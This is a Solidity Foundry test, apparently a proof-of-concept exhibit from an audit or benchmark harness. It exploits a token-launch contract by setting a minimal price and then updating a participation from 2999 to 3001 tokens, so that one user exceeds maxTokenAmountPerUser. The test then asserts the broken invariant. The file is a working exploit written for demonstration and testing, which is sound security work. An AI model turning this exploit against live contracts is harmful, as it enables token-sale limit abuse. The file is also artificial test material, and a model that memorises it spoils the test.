// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;

import "./ExhibitHarness.sol";
import "../../src/Launch.sol";
import "../../src/Types.sol";

contract Exploit_184_L02_r4 is ExhibitHarness {
    address internal attacker = address(0xBEEF);
    bytes32 internal constant PART_ID_1 = keccak256("part1");
    bytes32 internal constant PART_ID_2 = keccak256("part2");
    bytes32 internal constant USER_ID = keccak256("user");

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_low_price_config", 1);
        _attacker(attacker);

        _setupLaunchGroup();
        _setLowPrice();
        _fundAttacker();

        _participate();
        _updateToExceedMax();

        uint256 max = launch.getLaunchGroupSettings(testLaunchGroupId).maxTokenAmountPerUser;
        uint256 finalAmount = launch.getParticipationInfo(PART_ID_2).tokenAmount;
        uint256 userTokens = launch.getUserTokensByLaunchGroup(testLaunchGroupId, USER_ID);

        // The invariant maxTokenAmountPerUser is broken: user now holds more than the max.
        assertGt(finalAmount, max, "token amount did not exceed max");
        assertGt(userTokens, max, "user token accounting did not exceed max");

        _impact("broken_invariant", 1);
        _impact("excess_token_amount", finalAmount - max);
    }

    function _setLowPrice() private {
        vm.prank(manager);
        launch.setLaunchGroupCurrency(
            testLaunchGroupId,
            address(currency),
            CurrencyConfig({tokenPriceBps: 1, isEnabled: true})
        );
    }

    function _fundAttacker() private {
        vm.prank(user1);
        currency.transfer(attacker, 1e18);
    }

    function _participate() private {
        ParticipationRequest memory req = ParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: testLaunchGroupId,
            launchParticipationId: PART_ID_1,
            userId: USER_ID,
            userAddress: attacker,
            tokenAmount: 2999 * 10 ** launch.tokenDecimals(),
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory sig = _signRequest(abi.encode(req));
        vm.startPrank(attacker);
        currency.approve(address(launch), type(uint256).max);
        launch.participate(req, sig);
        vm.stopPrank();
    }

    function _updateToExceedMax() private {
        UpdateParticipationRequest memory req = UpdateParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: testLaunchGroupId,
            prevLaunchParticipationId: PART_ID_1,
            newLaunchParticipationId: PART_ID_2,
            userId: USER_ID,
            userAddress: attacker,
            tokenAmount: 3001 * 10 ** launch.tokenDecimals(),
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory sig = _signRequest(abi.encode(req));
        vm.prank(attacker);
        launch.updateParticipation(req, sig);
    }
}
